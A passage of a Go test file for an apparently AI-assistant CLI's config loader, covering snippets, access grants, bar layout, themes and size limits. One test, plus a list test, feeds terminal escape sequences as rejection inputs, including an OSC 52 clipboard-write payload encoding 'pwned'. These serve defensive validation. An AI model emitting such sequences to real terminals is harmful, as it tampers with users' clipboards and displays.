	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "not a prompt or a table") {
		t.Errorf("got error %v", err)
	}
}

func TestRichConfiguredSnippetsAreLoaded(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	contents := `[snippet]
review = { prompt = "  Review {{ .Arg }}.  ", description = "  Review changes.  ", arguments = "optional" }
`
	if err := writeConfigFile(path, contents); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	definition := config.Snippets["review"]
	if definition.Prompt != "Review {{ .Arg }}." || definition.Description != "Review changes." ||
		definition.Arguments != snippets.ArgumentsOptional {
		t.Errorf("got snippet %#v", definition)
	}
}

func TestSnippetDescriptionAndArgumentsAreOptional(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[snippet]\nreview = { prompt = \"Review {{ .Arg }}.\" }\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	definition := config.Snippets["review"]
	if definition.Description != "" || definition.Arguments != "" {
		t.Errorf("got snippet %#v", definition)
	}
}

func TestSnippetPromptFilesAreRelativeToTheConfig(t *testing.T) {
	configDirectory := t.TempDir()
	promptDirectory := filepath.Join(configDirectory, "snippets")
	if err := os.Mkdir(promptDirectory, 0o700); err != nil {
		t.Fatal(err)
	}
	promptPath := filepath.Join(promptDirectory, "review.md")
	if err := os.WriteFile(promptPath, []byte("  Review {{ .Arg }}.  \n"), 0o600); err != nil {
		t.Fatal(err)
	}
	configPath := filepath.Join(configDirectory, "config.toml")
	contents := `[snippet]
review = { file = "snippets/review.md", description = "Review changes.", arguments = "required" }
`
	if err := writeConfigFile(configPath, contents); err != nil {
		t.Fatal(err)
	}

	config, err := Load(configPath)
	if err != nil {
		t.Fatal(err)
	}
	definition := config.Snippets["review"]
	if definition.Prompt != "Review {{ .Arg }}." || definition.File != promptPath {
		t.Errorf("got snippet %#v", definition)
	}
}

func TestAMissingSnippetPromptFileIsRejected(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	contents := `[snippet]
review = { file = "missing.md", description = "Review changes.", arguments = "required" }
`
	if err := writeConfigFile(path, contents); err != nil {
		t.Fatal(err)
	}
	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "snippet.review") {
		t.Errorf("got error %v", err)
	}
}

func TestRichSnippetDefinitionsAreValidated(t *testing.T) {
	for name, definition := range map[string]string{
		"both sources":          `{ prompt = "Prompt", file = "prompt.md", description = "Description", arguments = "none" }`,
		"missing source":        `{ description = "Description", arguments = "none" }`,
		"multiline description": "{ prompt = \"Prompt\", description = \"\"\"\nfirst\nsecond\n\"\"\", arguments = \"none\" }",
		"invalid arguments":     `{ prompt = "Prompt", description = "Description", arguments = "sometimes" }`,
		"unknown field":         `{ prompt = "Prompt", description = "Description", arguments = "none", extra = "x" }`,
	} {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			if err := writeConfigFile(path, "[snippet]\nreview = "+definition+"\n"); err != nil {
				t.Fatal(err)
			}
			if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "snippet.review") {
				t.Errorf("got error %v", err)
			}
		})
	}
}

func TestConfiguredSnippetPromptsCannotBeEmpty(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	contents := `[snippet]
review = { prompt = "  ", description = "Review changes.", arguments = "none" }
`
	if err := writeConfigFile(path, contents); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), "snippet.review") {
		t.Errorf("expected snippet.review error, got %v", err)
	}
}

func TestConfiguredAccessPathsAreResolved(t *testing.T) {
	configDir := t.TempDir()
	path := filepath.Join(configDir, "config.toml")
	home := t.TempDir()
	t.Setenv("HOME", home)
	contents := "[grant]\ndeny = [\"/secrets/foo.txt\"]\nread = [\"~/reference\"]\nwrite = [\"output\"]\nexec = [\"/opt/tools\"]\n" +
		"path = [\"~/toolbox/bin\"]\nhome = [\"~/.gitconfig\"]\n"
	if err := writeConfigFile(path, contents); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	assertPaths := func(name string, got, want []string) {
		t.Helper()
		if len(got) != len(want) {
			t.Fatalf("%s got %#v, want %#v", name, got, want)
		}
		for i := range want {
			if got[i] != want[i] {
				t.Errorf("%s path %d is %q, want %q", name, i, got[i], want[i])
			}
		}
	}
	assertPaths("deny", config.Grants.Deny, []string{"/secrets/foo.txt"})
	assertPaths("read", config.Grants.Read, []string{filepath.Join(home, "reference")})
	assertPaths("write", config.Grants.Write, []string{filepath.Join(configDir, "output")})
	assertPaths("exec", config.Grants.Exec, []string{"/opt/tools"})
	assertPaths("path", config.Grants.Path, []string{filepath.Join(home, "toolbox", "bin")})
	assertPaths("home", config.Grants.Home, []string{filepath.Join(home, ".gitconfig")})
}

func TestAPathMappedIntoTheShellHomeMustComeFromTheHomeDirectory(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	t.Setenv("HOME", t.TempDir())
	if err := writeConfigFile(path, "[grant]\nhome = [\"/etc/gitconfig\"]\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil {
		t.Fatal("expected an error")
	}
	if !strings.Contains(err.Error(), "grant.home") {
		t.Errorf("the error does not name the setting: %v", err)
	}
}

func TestTheBuiltInBarLayoutCanBeBuilt(t *testing.T) {
	layoutFrom(t, "")
}

func TestFastModeCanBePlacedIndependently(t *testing.T) {
	layout := layoutFrom(t, `
		[bar.top]
		center = [{ segment = "fast-mode" }]
	`)

	if got := len(layout[segment.TopCenter]); got != 1 {
		t.Errorf("got %d segments", got)
	}
	instance, isNamed := layout[segment.TopCenter][0].(segment.Instance)
	if !isNamed || instance.Name != "fast-mode" {
		t.Errorf("built segment lost its configured name: %#v", layout[segment.TopCenter][0])
	}
}

func TestWhatAConfigDoesNotMentionKeepsItsDefault(t *testing.T) {
	defaults := layoutFrom(t, "")
	layout := layoutFrom(t, `
		[bar.bottom]
		left = [{ segment = "workspace-dir" }, { segment = "mode-toggle" }]
	`)

	if got := len(layout[segment.BottomLeft]); got != 2 {
		t.Errorf("expected what the file said, got %d segments", got)
	}

	for _, position := range segment.Positions {
		if position == segment.BottomLeft {
			continue
		}

		if got, want := len(layout[position]), len(defaults[position]); got != want {
			t.Errorf("expected the default at %s to have %d segments, got %d", position, want, got)
		}
	}
}

func TestAnOverrideCanReplaceAGlobalBarPosition(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, "[bar.top]\ncenter = [{ segment = \"scroll-overflow\", direction = \"up\" }]\n"); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "oh.toml")
	if err := os.WriteFile(overridePath, []byte("[bar.top]\ncenter = [{ segment = \"workspace-dir\", type = \"base\" }]\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}
	layout, err := settings.BuildLayout(testSegments())
	if err != nil {
		t.Fatal(err)
	}
	if reports := settings.ListUnknownSettings(); len(reports) > 0 {
		t.Fatal(reports)
	}
	if got := len(layout[segment.TopCenter]); got != 1 {
		t.Errorf("got %d segments", got)
	}
	override, exists := settings.GetOverride()
	if !exists || !slices.Equal(override.Settings, []string{"bar.top.center"}) {
		t.Errorf("got override %#v, exists=%t", override, exists)
	}
}

func TestAnEmptyListClearsWhatTheDefaultPutThere(t *testing.T) {
	layout := layoutFrom(t, "[bar.top]\nright = []\n")

	if got := len(layout[segment.TopRight]); got != 0 {
		t.Errorf("expected the rule to be cleared, got %d segments", got)
	}
}

func TestAPlacementNamingASegmentThatIsNotOfferedSaysWhereAndWhatInstead(t *testing.T) {
	_, err := brokenLayout(t, `
		[bar.top]
		center = [{ segment = "weather" }]
	`)
	if err == nil {
		t.Fatal("expected an unknown segment to be refused")
	}

	for _, want := range []string{"top.center", "weather", "activity"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("expected %q to mention %q", err, want)
		}
	}
}

func TestAPlacementGivenOptionsItsSegmentRefusesIsRefused(t *testing.T) {
	_, err := brokenLayout(t, `
		[bar.top]
		center = [{ segment = "scroll-overflow", direction = "sideways" }]
	`)
	if err == nil {
		t.Fatal("expected a bad direction to be refused")
	}

	for _, want := range []string{"top.center", "scroll", "sideways"} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("expected %q to mention %q", err, want)
		}
	}
}

func TestAPlacementGivenTextTheTerminalWouldObeyIsRefused(t *testing.T) {
	for name, written := range map[string]string{
		"escape":  `\u001b[2Jbasename`,
		"osc":     `\u001b]52;c;cHduZWQ=\u0007`,
		"bell":    `basename\u0007`,
		"newline": `base\nname`,
		"tab":     `base\tname`,
	} {
		t.Run(name, func(t *testing.T) {
			_, err := brokenLayout(t, `
				[bar.top]
				center = [{ segment = "workspace-dir", type = "`+written+`" }]
			`)
			if err == nil {
				t.Fatal("expected the text to be refused")
			}

			for _, want := range []string{"top.center", "workspace-dir", "instruction"} {
				if !strings.Contains(err.Error(), want) {
					t.Errorf("expected %q to mention %q", err, want)
				}
			}
		})
	}
}

func TestAPlacementGivenAListHoldingSuchTextIsRefused(t *testing.T) {
	config := configFrom(t, `
		[bar.top]
		center = [{ segment = "frames", frames = ["ok", "\u001b]52;c;cHduZWQ=\u0007"] }]
	`)

	registry := testSegments()
	registry["frames"] = func(options segment.Options) (segment.Segment, error) {
		var args struct {
			Frames []string `toml:"frames"`
		}
		if err := options.Read(&args); err != nil {
			return nil, err
		}

		return inertSegment{}, nil
	}

	_, err := config.BuildLayout(registry)
	if err == nil {
		t.Fatal("expected the list to be refused")
	}
	if !strings.Contains(err.Error(), "frames[1]") {
		t.Errorf("expected %q to name the entry it refused", err)
	}
}

func TestAPlacementGivenOrdinaryTextIsKept(t *testing.T) {
	config := configFrom(t, `
		[bar.top]
		center = [{ segment = "session-name", emoji = true }, { segment = "local-time", format = "15:04 🦫 ünïcode" }]
	`)

	registry := testSegments()
	registry["local-time"] = func(options segment.Options) (segment.Segment, error) {
		var args struct {
			Format string `toml:"format"`
		}
		if err := options.Read(&args); err != nil {
			return nil, err
		}
		if args.Format != "15:04 🦫 ünïcode" {
			return nil, fmt.Errorf("got format %q", args.Format)
		}

		return inertSegment{}, nil
	}

	if _, err := config.BuildLayout(registry); err != nil {
		t.Fatal(err)
	}
}

func TestAPlacementSettingWhatItsSegmentDoesNotReadIsReported(t *testing.T) {
	config := configFrom(t, `
		[bar.top]
		center = [{ segment = "workspace-dir", loudly = true }]
	`)

	if _, err := config.BuildLayout(testSegments()); err != nil {
		t.Fatal(err)
	}

	reports := config.ListUnknownSettings()
	if len(reports) == 0 {
		t.Fatal("expected a setting nothing reads to be reported")
	}
	if !strings.Contains(strings.Join(reports, "\n"), "loudly") {
		t.Errorf("expected %q to name the setting", reports)
	}
}

func TestTheBuiltInDefaultsSetEverySettingThereIs(t *testing.T) {
	var written map[string]any
	if _, err := toml.Decode(defaultsTOML, &written); err != nil {
		t.Fatal(err)
	}

	for _, key := range []string{
		"version", "default", "input", "snippet", "skill", "grant", "bar",
	} {
		if _, ok := written[key]; !ok {
			t.Errorf("expected the defaults to say what %q is", key)
		}
	}
}

type inertSegment struct{}

func (inertSegment) Render(segment.Context) string {
	return ""
}

func inertFactory(segment.Options) (segment.Segment, error) {
	return inertSegment{}, nil
}

func testSegments() segment.Registry {
	return segment.Registry{
		"activity-spinner":   inertFactory,
		"cache-usage":        inertFactory,
		"context-usage":      inertFactory,
		"fast-mode":          inertFactory,
		"mode-toggle":        inertFactory,
		"grants":             inertFactory,
		"forwards":           inertFactory,
		"approvals":          inertFactory,
		"workspace-dir":      workspaceDir.New(work.At("/tmp/somewhere")),
		"active-model":       inertFactory,
		"scroll-overflow":    scrollOverflow.New,
		"session-name":       inertFactory,
		"session-spend":      inertFactory,
		"local-time":         inertFactory,
		"turn-timer":         inertFactory,
		"turn-count":         inertFactory,
		"git-branch":         inertFactory,
		"git-status":         inertFactory,
		"tasks":              inertFactory,
		"subagents":          inertFactory,
		"stash-count":        inertFactory,
		"view":               inertFactory,
		"subscription-usage": inertFactory,
	}
}

func writeConfigFile(path string, body string) error {
	version := fmt.Sprintf("version = %d\n", Format)

	return os.WriteFile(path, []byte(version+body), 0o600)
}

func configFrom(t *testing.T, body string) Config {
	t.Helper()

	if body == "" {
		config, err := Load("")
		if err != nil {
			t.Fatal(err)
		}

		return config
	}

	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, undent(body)); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	return config
}

func undent(body string) string {
	var out strings.Builder
	for row := range strings.SplitSeq(strings.TrimSpace(body), "\n") {
		out.WriteString(strings.TrimLeft(row, "\t"))
		out.WriteString("\n")
	}

	return out.String()
}

func layoutFrom(t *testing.T, body string) segment.Layout {
	t.Helper()

	layout, err := configFrom(t, body).BuildLayout(testSegments())
	if err != nil {
		t.Fatal(err)
	}

	return layout
}

func brokenLayout(t *testing.T, body string) (segment.Layout, error) {
	t.Helper()

	return configFrom(t, body).BuildLayout(testSegments())
}

func TestAConfigWrittenBeforeThemesExistedNeedsNoMigrating(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, fmt.Appendf(nil, "version = %d\n[ui]\ncurrency = \"GBP\"\n", Format), 0o600); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatalf("a config from before themes existed was refused: %v", err)
	}
	if !config.Ui.Theme.Equals(style.GetDefaultTheme()) {
		t.Errorf("got theme %+v, want defaults %+v", config.Ui.Theme, style.GetDefaultTheme())
	}
}

func TestAThemeOverridesOneColourWithoutDroppingTheRest(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.dark]
		accent = "#010203"
	`)

	if config.Ui.Theme.Dark.Accent != "#010203" {
		t.Errorf("got accent colour %q", config.Ui.Theme.Dark.Accent)
	}
	if config.Ui.Theme.Dark.Danger != style.GetDefaultTheme().Dark.Danger {
		t.Errorf("got status danger colour %q, want default %q", config.Ui.Theme.Dark.Danger, style.GetDefaultTheme().Dark.Danger)
	}
}

func TestTheDefaultsFileSpellsTheBuiltInTheme(t *testing.T) {
	config := configFrom(t, "")

	if !config.Ui.Theme.Equals(style.GetDefaultTheme()) {
		t.Errorf("the defaults file draws %+v, but the built-in theme is %+v", config.Ui.Theme.Tool, style.GetDefaultTheme().Tool)
	}
}

func TestAToolThemeOverridesOnePartWithoutDroppingTheRest(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.tool.skill]
		default = { name = "consult-chart" }
	`)

	appearance := config.Ui.Theme.Tool["skill"].Default
	if appearance.Name != "consult-chart" {
		t.Errorf("got tool name %q", appearance.Name)
	}
	if appearance.Paint != "skill" || appearance.Focus != "skill" {
		t.Errorf("got appearance %+v, want the default paints", appearance)
	}
	if got := config.Ui.Theme.Tool["bash"].Default.Name; got != "$" {
		t.Errorf("unrelated bash name became %q", got)
	}
}

func TestAToolDefaultReachesEveryActionThatSetsNothingOfItsOwn(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.tool.task]
		default = { paint = "danger" }
	`)

	resolved := config.Ui.Theme.Tool.Resolve()
	for kind, want := range map[string]style.ToolPaint{
		"task":         "danger",
		"task_stop":    "danger",
		"task_restart": "danger",
		"task_status":  "danger",
		"task_output":  "danger",
		"task_list":    "danger",
	} {
		if got := resolved[kind].Paint; got != want {
			t.Errorf("%s is painted %q, want %q", kind, got, want)
		}
	}
	if got := resolved["task_output"].Name; got != "cat" {
		t.Errorf("the output action was renamed %q", got)
	}
	if got := resolved["forward_add"].Paint; got != "" {
		t.Errorf("another tool was repainted %q", got)
	}
}

func TestAnActionCanBeRestyledAlone(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.tool.task]
		restart = { name = "launch" }
		output = { paint = "dim" }
	`)

	resolved := config.Ui.Theme.Tool.Resolve()
	if got := resolved["task_restart"]; got.Name != "launch" || got.Paint != "" {
		t.Errorf("task_restart resolves to %+v, want the new name and no paint of its own", got)
	}
	if got := resolved["task_output"]; got.Name != "cat" || got.Paint != "dim" {
		t.Errorf("task_output resolves to %+v, want the default name and the new paint", got)
	}
	if got := resolved["task_stop"]; got.Name != "stop" {
		t.Errorf("an untouched action was renamed %q", got.Name)
	}
}

func TestAToolTheNamesAreNotBuiltInCanBeThemedWithActions(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.tool.deploy]
		default = { name = "ship", paint = "danger" }
		dry_run = { paint = "dim" }
	`)

	resolved := config.Ui.Theme.Tool.Resolve()
	if got := resolved["deploy"]; got.Name != "ship" || got.Paint != "danger" {
		t.Errorf("deploy resolves to %+v", got)
	}
	if got := resolved["deploy_dry_run"]; got.Name != "dry_run" || got.Paint != "dim" {
		t.Errorf("deploy_dry_run resolves to %+v", got)
	}
}

func TestAProjectActionOverrideInheritsTheGlobalAppearance(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, `
		[ui.theme.tool.task]
		default = { paint = "#010203" }
		restart = { name = "launch", paint = "#040506" }
	`); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "oh.toml")
	if err := os.WriteFile(overridePath, []byte(`
		[ui.theme.tool.task]
		restart = { name = "kick-off" }
	`), 0o600); err != nil {
		t.Fatal(err)
	}

	config, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}

	resolved := config.Ui.Theme.Tool.Resolve()
	if got := resolved["task_restart"]; got.Name != "kick-off" || got.Paint != "#040506" {
		t.Errorf("task_restart resolves to %+v, want the local name with the global paint", got)
	}
	if got := resolved["task_stop"]; got.Paint != "#010203" {
		t.Errorf("task_stop is painted %q, want the global default", got.Paint)
	}
}

func TestLoadingAConfigDoesNotChangeTheBuiltInTheme(t *testing.T) {
	configFrom(t, `
		[ui.theme.tool.task]
		restart = { name = "launch" }
		default = { paint = "dim" }
	`)

	if got := style.GetDefaultTheme().Tool["task"].Actions["restart"].Name; got != "restart" {
		t.Errorf("a loaded config changed the built-in theme: %q", got)
	}
	if got := style.GetDefaultTheme().Tool["task"].Default.Paint; got != "" {
		t.Errorf("a loaded config changed the built-in paint to %q", got)
	}
}

func TestAProjectToolThemeOverrideInheritsTheGlobalAppearance(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, `
		[ui.theme.tool.skill]
		default = { name = "consult-chart", paint = "#010203", focus = "#040506" }
	`); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "oh.toml")
	if err := os.WriteFile(overridePath, []byte(`
		[ui.theme.tool.skill]
		default = { name = "read-chart" }
	`), 0o600); err != nil {
		t.Fatal(err)
	}

	config, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatal(err)
	}
	appearance := config.Ui.Theme.Tool["skill"].Default
	if appearance.Name != "read-chart" || appearance.Paint != "#010203" || appearance.Focus != "#040506" {
		t.Errorf("got appearance %+v, want the local name with global paints", appearance)
	}
}

func TestAnInvalidToolAppearanceIsRefused(t *testing.T) {
	for name, body := range map[string]string{
		"empty name": `[ui.theme.tool.read]
default = { name = "" }
`,
		"control in name": "[ui.theme.tool.read]\ndefault = { name = \"bad\u0007name\" }\n",
		"invalid paint": `[ui.theme.tool.read]
default = { paint = "chartreuse" }
`,
		"invalid action paint": `[ui.theme.tool.task]
restart = { paint = "chartreuse" }
`,
		"unknown key": `[ui.theme.tool.read]
default = { colour = "dim" }
`,
		"number for a name": `[ui.theme.tool.read]
default = { name = 7 }
`,
		"tool that is not a table": `[ui.theme.tool]
read = "read"
`,
		"appearance beside the actions": `[ui.theme.tool.read]
name = "read"
`,
		"tools that are not a table": `[ui.theme]
tool = "read"
`,
	} {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			if err := writeConfigFile(path, body); err != nil {
				t.Fatal(err)
			}
			if _, err := Load(path); err == nil {
				t.Error("invalid tool appearance was accepted")
			}
		})
	}
}

func TestAThemeColourCanUseTheTerminalDefault(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.dark]
		dim = "default"
	`)

	if config.Ui.Theme.Dark.Dim != "" {
		t.Errorf("got dim colour %q, want the terminal default", config.Ui.Theme.Dark.Dim)
	}
}

func TestAnInvalidThemeColourIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui.theme.dark]\ndanger = \"red\"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), "#rrggbb") {
		t.Fatalf("got %v, want a colour format error", err)
	}
}

func TestEveryStreamingModeIsAccepted(t *testing.T) {
	for name, want := range map[string]output.StreamingMode{
		"asap":  output.StreamingModeASAP,
		"line":  output.StreamingModeLine,
		"paced": output.StreamingModePaced,
	} {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := writeConfigFile(path, "[ui]\nstreaming = \""+name+"\"\n"); err != nil {
			t.Fatal(err)
		}

		config, err := Load(path)
		if err != nil {
			t.Fatal(err)
		}
		if config.Ui.StreamingMode != want {
			t.Errorf("streaming = %q read as %d, want %d", name, config.Ui.StreamingMode, want)
		}
	}
}

func TestAnUnknownStreamingModeNamesTheOnesThatExist(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\nstreaming = \"instant\"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil {
		t.Fatal("expected an unknown streaming mode to be refused")
	}
	for _, name := range []string{"instant", "asap", "line", "paced"} {
		if !strings.Contains(err.Error(), name) {
			t.Errorf("expected %q to be named, got %v", name, err)
		}
	}
}

func TestAStreamingModeThatIsNotTextIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\nstreaming = 3\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil {
		t.Fatal("expected a streaming mode that is not text to be refused")
	}
}

func TestTheStreamingModeDefaultsToWholeLines(t *testing.T) {
	config, err := Load("")
	if err != nil {
		t.Fatal(err)
	}
	if config.Ui.StreamingMode != output.StreamingModeLine {
		t.Errorf("got streaming mode %d, want whole lines", config.Ui.StreamingMode)
	}
}

func TestAConfigWrittenBeforeTheStreamingModeExistedNeedsNoMigrating(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, fmt.Appendf(nil, "version = %d\n[ui]\ncurrency = \"GBP\"\n", Format), 0o600); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatalf("a config from before the setting existed was refused: %v", err)
	}
	if config.Ui.StreamingMode != output.StreamingModeLine {
		t.Errorf("got streaming mode %d, want whole lines", config.Ui.StreamingMode)
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got %v", reports)
	}
}

func TestTheToolOutputLimitDefaultsToTwelveKilobytes(t *testing.T) {
	config, err := Load("")
	if err != nil {
		t.Fatal(err)
	}
	if config.Defaults.ToolOutput.Bytes != 12*1024 {
		t.Errorf("got tool output limit %d, want %d", config.Defaults.ToolOutput.Bytes, 12*1024)
	}
}

func TestNothingIsDebuggedByDefault(t *testing.T) {
	config, err := Load("")
	if err != nil {
		t.Fatal(err)
	}
	if config.Debug.ShouldRecordStalls {
		t.Error("expected no stalls recorded by default")
	}
	if config.Debug.ShouldProfileCPU {
		t.Error("expected no processor profile by default")
	}
	if config.Debug.ShouldProfileHeap {
		t.Error("expected no heap profile by default")
	}
	if config.Debug.ShouldRecordWire {
		t.Error("expected no wire transcript by default")
	}
}

func TestTheDebugSettingsAreRead(t *testing.T) {
	config := configFrom(t, `
		[debug]
		stalls = true
		cpu_profile = true
		heap_profile = true
		wire = true
	`)

	if !config.Debug.ShouldRecordStalls {
		t.Error("expected stalls recorded")
	}
	if !config.Debug.ShouldProfileCPU {
		t.Error("expected the processor profiled")
	}
	if !config.Debug.ShouldProfileHeap {
		t.Error("expected the heap profiled")
	}
	if !config.Debug.ShouldRecordWire {
		t.Error("expected the wire recorded")
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got %v", reports)
	}
}

func TestTheToolOutputLimitIsRead(t *testing.T) {
	config := configFrom(t, `
		[default]
		tool_output = "48K"
	`)

	if config.Defaults.ToolOutput.Bytes != 48*1024 {
		t.Errorf("got tool output limit %d, want %d", config.Defaults.ToolOutput.Bytes, 48*1024)
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got %v", reports)
	}
}

func TestSubagentConcurrencyDefaultsToFiveAndCanBeOverridden(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, ""); err != nil {
		t.Fatal(err)
	}
	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if config.Subagent.Concurrency != 5 {
		t.Errorf("got default concurrency %d, want 5", config.Subagent.Concurrency)
	}

	if err := writeConfigFile(path, "[subagent]\nconcurrency = 8\n"); err != nil {
		t.Fatal(err)
	}
	if config, err = Load(path); err != nil {
		t.Fatal(err)
	}
	if config.Subagent.Concurrency != 8 {
		t.Errorf("got concurrency %d, want 8", config.Subagent.Concurrency)
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got %v", reports)
	}
}

func TestASubagentConcurrencyBelowOneIsRefused(t *testing.T) {
	for _, value := range []int{0, -1} {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := writeConfigFile(path, "[subagent]\nconcurrency = "+strconv.Itoa(value)+"\n"); err != nil {
			t.Fatal(err)
		}
		if _, err := Load(path); err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.SettingMinimum, "subagent.concurrency", 1, value)) {
			t.Errorf("concurrency %d: got %v, want a complaint about subagent.concurrency", value, err)
		}
	}
}

func TestAToolOutputLimitTooSmallToSayAnythingWithIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[default]\ntool_output = \"3\"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.ToolOutputTooSmall, "default.tool_output", minimumToolOutputBytes)) {
		t.Errorf("got %v, want a complaint about default.tool_output", err)
	}
}

func TestAToolOutputLimitThatIsNotASizeIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[default]\ntool_output = \"a bit\"\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.SizeShape, "a bit")) {
		t.Errorf("got %v, want a complaint about the size", err)
	}
}

func TestAConfigWrittenBeforeTheToolOutputLimitExistedNeedsNoMigrating(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, fmt.Appendf(nil, "version = %d\n[ui]\ncurrency = \"GBP\"\n", Format), 0o600); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatalf("a config from before the setting existed was refused: %v", err)
	}
	if config.Defaults.ToolOutput.Bytes != 12*1024 {
		t.Errorf("got tool output limit %d, want the default %d", config.Defaults.ToolOutput.Bytes, 12*1024)
	}
}

func TestASizeIsReadPlainlyOrWithAUnitAfterIt(t *testing.T) {
	sizes := []struct {
		written string
		want    int
	}{
		{"0", 0},
		{"512", 512},
		{"12K", 12 * 1024},
		{" 12k ", 12 * 1024},
		{"2M", 2 * 1024 * 1024},
		{"1G", 1024 * 1024 * 1024},
	}

	for _, size := range sizes {
		var read Size
		if err := read.UnmarshalText([]byte(size.written)); err != nil {
			t.Errorf("%q was refused: %v", size.written, err)
		} else if read.Bytes != size.want {
			t.Errorf("%q read as %d, want %d", size.written, read.Bytes, size.want)
		}
	}
}

func TestASizeThatIsNotOneIsRefused(t *testing.T) {
	for _, written := range []string{"", "K", "-1", "12KB", "one", "1.5M"} {
		var size Size
		if err := size.UnmarshalText([]byte(written)); err == nil {
			t.Errorf("%q was read as %d, want a complaint", written, size.Bytes)
		}
	}
}

func TestTheGroupingIsReadAsWritten(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\ngrouping = [\"notice\", \"reasoning\", \"tool\", \"answer\"]\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	want, err := output.ParseGrouping([]string{"notice", "reasoning", "tool", "answer"})
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(config.Ui.Grouping, want) {
		t.Errorf("got grouping %+v, want %+v", config.Ui.Grouping, want)
	}
}

func TestAnUnknownGroupIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\ngrouping = [\"notice\", \"thinking\", \"answer\"]\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil {
		t.Fatal("expected an unknown group to be refused")
	}
	for _, name := range []string{"thinking", "reasoning", "tool"} {
		if !strings.Contains(err.Error(), name) {
			t.Errorf("expected %q to be named, got %v", name, err)
		}
	}
}

func TestAGroupingThatIsNotAListIsRefused(t *testing.T) {
